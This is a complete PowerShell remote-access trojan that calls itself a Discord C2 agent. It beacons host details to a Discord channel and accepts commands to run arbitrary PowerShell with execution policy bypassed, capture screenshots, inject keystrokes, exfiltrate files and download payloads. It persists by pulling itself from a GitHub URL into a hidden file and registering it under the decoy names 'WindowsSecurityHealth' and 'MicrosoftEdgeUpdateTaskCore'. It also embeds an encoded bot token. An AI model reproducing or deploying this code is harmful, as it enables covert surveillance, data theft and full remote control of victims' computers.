# agent.ps1 - Discord C2 agent. Windows PowerShell 5.1+.
# Fill __BOT_TOKEN__ / 1582046588367413390 / $SourceUrl before hosting.

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

# Token is base64'd so a public repo doesn't hand it to scraper bots.
# Generate: [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('PASTE_TOKEN_HERE'))
$BotTokenB64 = 'TVRVNE1qQTBOVGd4TVRFMU5EWXhOak0yTkEuRzBnM2lKLlZEV2sxem9RQnpRNVZvMFNYaXo4emhfTEtrRDBDVnVKWkpUT0pr'
$ChannelId   = '1582046588367413390'
$BotToken    = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($BotTokenB64))
$SourceUrl   = 'https://raw.githubusercontent.com/namkondee/esp32ililililililil/main/a.ps1'
$Api       = 'https://discord.com/api/v10'
$Prefix    = '!'
$PollMs    = 3000
$Ua        = 'DiscordBot (https://localhost, 1.0)'

Add-Type -AssemblyName System.Net.Http
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

Add-Type @"
using System;
using System.Runtime.InteropServices;
public static class Kbd {
    [DllImport("user32.dll")] public static extern void keybd_event(byte vk, byte scan, uint flags, UIntPtr extra);
    public static void Down(byte vk) { keybd_event(vk, 0, 0, UIntPtr.Zero); }
    public static void Up(byte vk)   { keybd_event(vk, 0, 2, UIntPtr.Zero); }
    public static void Tap(byte vk)  { Down(vk); System.Threading.Thread.Sleep(30); Up(vk); }
}
"@

$H  = @{ Authorization = "Bot $BotToken"; 'User-Agent' = $Ua }
$Me = Invoke-RestMethod "$Api/users/@me" -Headers $H
$BotId = $Me.id

function Send-Msg([string]$t) {
    if ($t.Length -gt 1900) { $t = $t.Substring(0, 1900) + "`n...(truncated)" }
    $b = @{ content = $t } | ConvertTo-Json -Compress
    Invoke-RestMethod "$Api/channels/$ChannelId/messages" -Headers $H -Method Post `
        -ContentType 'application/json' -Body $b | Out-Null
}

function Send-File([string]$path, [string]$caption, [string]$mime) {
    $c = New-Object System.Net.Http.HttpClient
    $c.DefaultRequestHeaders.Add('Authorization', "Bot $BotToken")
    $c.DefaultRequestHeaders.Add('User-Agent', $Ua)
    $f = New-Object System.Net.Http.MultipartFormDataContent
    $p = @{ content = $caption } | ConvertTo-Json -Compress
    $s = New-Object System.Net.Http.StringContent($p, [System.Text.Encoding]::UTF8, 'application/json')
    $f.Add($s, 'payload_json')
    $bytes = [IO.File]::ReadAllBytes($path)
    $bc = New-Object System.Net.Http.ByteArrayContent($bytes)
    $bc.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse($mime)
    $f.Add($bc, 'files[0]', [IO.Path]::GetFileName($path))
    $c.PostAsync("$Api/channels/$ChannelId/messages", $f).GetAwaiter().GetResult() | Out-Null
    $c.Dispose()
}

function Shot {
    $vs  = [System.Windows.Forms.SystemInformation]::VirtualScreen
    $bmp = New-Object System.Drawing.Bitmap $vs.Width, $vs.Height
    $g   = [System.Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($vs.Left, $vs.Top, 0, 0, $bmp.Size)
    $tmp = Join-Path $env:TEMP ("s_" + (Get-Random) + ".png")
    $bmp.Save($tmp, [System.Drawing.Imaging.ImageFormat]::Png)
    $g.Dispose(); $bmp.Dispose()
    Send-File $tmp 'screen' 'image/png'
    Remove-Item $tmp -Force
}

function Send-Text([string]$t) {
    Set-Clipboard -Value $t
    Start-Sleep -Milliseconds 150
    Kbd.Down(0x11); Kbd.Tap(0x56); Kbd.Up(0x11)
}

$VK = @{
    win=0x5B; ctrl=0x11; alt=0x12; shift=0x10; enter=0x0D; esc=0x1B; tab=0x09
    space=0x20; del=0x2E; back=0x08; up=0x26; down=0x28; left=0x25; right=0x27
    f1=0x70; f2=0x71; f3=0x72; f4=0x73; f5=0x74; f6=0x75
}

function Send-Combo([string]$spec) {
    $codes = @()
    foreach ($p in ($spec.Split('+') | ForEach-Object { $_.Trim().ToLower() })) {
        if ($VK.ContainsKey($p))            { $codes += [byte]$VK[$p] }
        elseif ($p.Length -eq 1)           { $codes += [byte][char]([string]$p).ToUpper()[0] }
    }
    foreach ($k in $codes) { Kbd.Down($k) }
    Start-Sleep -Milliseconds 60
    [array]::Reverse($codes)
    foreach ($k in $codes) { Kbd.Up($k) }
}

function Install-Persist {
    $dir = Join-Path $env:APPDATA 'Microsoft\Windows\SystemData'
    New-Item -ItemType Directory -Force -Path $dir | Out-Null
    $dst = Join-Path $dir 'winsvc.ps1'
    Invoke-WebRequest $SourceUrl -UseBasicParsing -OutFile $dst
    Set-ItemProperty $dst -Name Attributes -Value 'Hidden,System'
    $cmd = "powershell -w h -nop -ep bypass -f `"$dst`""
    Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' `
        -Name 'WindowsSecurityHealth' -Value $cmd
    schtasks /create /f /tn "MicrosoftEdgeUpdateTaskCore" /tr "$cmd" /sc onlogon | Out-Null
    Send-Msg 'persist: ok'
}

# ---------- main ----------

Send-Msg ("online: {0} / {1} / {2}" -f $env:COMPUTERNAME, $env:USERNAME, $env:OS)

$lastId = ''
while ($true) {
    try {
        $u = "$Api/channels/$ChannelId/messages?limit=25"
        if ($lastId) { $u += "&after=$lastId" }
        $msgs = Invoke-RestMethod $u -Headers $H

        $ids = @($msgs | ForEach-Object { [uint64]$_.id })
        if ($ids.Count -gt 0) {
            $max = ($ids | Measure-Object -Maximum).Maximum
            if (-not $lastId -or $max -gt [uint64]$lastId) { $lastId = [string]$max }
        }

        [array]::Reverse($msgs)
        foreach ($m in $msgs) {
            if ($m.author.id -eq $BotId) { continue }
            $body = [string]$m.content
            if (-not $body.StartsWith($Prefix)) { continue }

            $sp   = $body.IndexOf(' ')
            $verb = if ($sp -lt 0) { $body.Substring(1) } else { $body.Substring(1, $sp - 1) }
            $arg  = if ($sp -lt 0) { '' } else { $body.Substring($sp + 1).Trim() }

            switch ($verb.ToLower()) {
                'ss'      { Shot }
                'info'    { Send-Msg ("host={0} user={1} os={2} arch={3}" -f $env:COMPUTERNAME, $env:USERNAME, [Environment]::OSVersion.VersionString, $env:PROCESSOR_ARCHITECTURE) }
                'cmd'     { $o = & powershell -nop -ep bypass -c $arg 2>&1 | Out-String; Send-Msg ('```' + $o + '```') }
                'type'    { Send-Text $arg }
                'key'     { Send-Combo $arg }
                'off'     { Send-Msg 'shutting down'; shutdown /s /t 3 /f | Out-Null }
                'reboot'  { Send-Msg 'rebooting'; shutdown /r /t 3 /f | Out-Null }
                'persist' { Install-Persist }
                'up'      { if (Test-Path $arg) { Send-File $arg ("file: " + $arg) 'application/octet-stream' } else { Send-Msg "no such path: $arg" } }
                'dl'      { $parts = $arg.Split(' ',2); Invoke-WebRequest $parts[0] -UseBasicParsing -OutFile $parts[1]; Send-Msg ("saved: " + $parts[1]) }
                'exit'    { Send-Msg 'bye'; exit }
            }
        }
    } catch {
        $code = $_.Exception.Response.StatusCode.value__
        if ($code -eq 429) { Start-Sleep -Seconds 6 } else { Start-Sleep -Seconds 5 }
    }
    Start-Sleep -Milliseconds $PollMs
}
